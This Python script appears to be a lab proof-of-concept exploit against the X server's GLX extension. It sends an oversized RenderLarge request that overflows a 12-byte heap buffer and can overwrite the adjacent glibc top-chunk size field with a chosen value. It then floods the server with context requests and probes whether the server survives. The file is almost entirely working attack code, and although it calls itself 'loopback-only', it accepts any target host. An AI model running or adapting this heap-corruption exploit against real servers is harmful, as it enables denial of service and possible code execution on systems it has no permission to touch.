#!/usr/bin/env python3
"""Loopback-only lab client: GLX RenderLarge with a chosen heap-field value.

The 12-byte `largeCmdBuf` is a glibc 0x20 chunk. Its adjacent (top) chunk
size field is at largeCmdBuf+24, i.e. payload data offset 24 after the
8-byte GL header of a first RenderLarge request. Only bytes 24..31 of
`data` differ from the pinned 0x44 attack payload. Pinned upstream request
builders from realwire.py are reused unchanged.
"""
import struct
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import realwire

FIELD_OFFSET = 24
FIELD_SIZE = 8


def main():
    host, port, mode = sys.argv[1], int(sys.argv[2]), sys.argv[3]
    value = int(sys.argv[4], 16) if len(sys.argv) > 4 else 0x4444444444444444
    c = realwire.Conn(host, port)
    opcode = c.query_extension("GLX")
    ctx_id = c.alloc_id()
    c.send(realwire.glx.CreateContextRequest(
        opcode=opcode, context_id=ctx_id, visual=c.root_visual, screen=0,
        share_list=0, is_direct=1).to_bytes("<"))
    pending = c.recv(0.4)
    if pending and pending[0] == 0:
        raise ConnectionError(f"CreateContext X11 error code={pending[1][1]}")

    raw = c.request(realwire.glx.MakeCurrentRequest(
        opcode=opcode, drawable=c.root_window, context_id=ctx_id).to_bytes("<"),
        "MakeCurrent")
    tag = struct.unpack_from("<I", raw, 8)[0]

    if mode == "safe":
        data_bytes = 12
        data = struct.pack("<II", 12, 1) + b"\x44" * 4
        shown = 0
    else:
        data_bytes = 4096
        data = bytearray(struct.pack("<II", 12, 1) +
                         b"\x44" * (data_bytes - 8))
        if mode == "chosen":
            data[FIELD_OFFSET:FIELD_OFFSET + FIELD_SIZE] = struct.pack("<Q", value)
        shown = int.from_bytes(data[FIELD_OFFSET:FIELD_OFFSET + FIELD_SIZE], "little")
        data = bytes(data)

    wire = realwire.glx.RenderLargeRequest(
        opcode=opcode, context_tag=tag, request_number=1, request_total=2,
        data_bytes=data_bytes, data=data).to_bytes("<")
    c.send(wire)
    print(f"GROOM_MODE={mode} FIELD_OFFSET={FIELD_OFFSET} "
          f"FIELD_VALUE=0x{shown:016x} SENT RenderLarge dataBytes={data_bytes} "
          f"cmdlen=12 opcode=1 wire_len={len(wire)}", flush=True)
    time.sleep(1.5)
    for k in range(8):
        try:
            c.send(realwire.glx.CreateContextRequest(
                opcode=opcode, context_id=c.alloc_id(), visual=c.root_visual,
                screen=0, share_list=0, is_direct=1).to_bytes("<"))
        except OSError as e:
            print(f"STRESS_SEND=NO iteration={k} ({e})", flush=True)
            break
    else:
        print("STRESS_SEND=YES contexts=8", flush=True)
    c.send(realwire.x11.QueryExtensionRequest(name="GLX").to_bytes("<"))
    for _ in range(8):
        try:
            r = c.recv()
        except ConnectionError as e:
            print(f"SERVER_ALIVE=NO ({e})", flush=True)
            break
        if r is None:
            print("SERVER_ALIVE=NO (no reply)", flush=True)
            break
        if r[0] == 0:
            print(f"PENDING_X11_ERROR code={r[1][1]} (skipped for liveness)",
                  flush=True)
            continue
        print("SERVER_ALIVE=YES", flush=True)
        break
    time.sleep(2.0)
    try:
        c.send(realwire.x11.QueryExtensionRequest(name="GLX").to_bytes("<"))
        r = c.recv()
        print(f"FINAL_ALIVE={'YES' if r is not None else 'UNKNOWN'}", flush=True)
    except ConnectionError as e:
        print(f"FINAL_ALIVE=NO ({e})", flush=True)
    c.close()


if __name__ == "__main__":
    main()
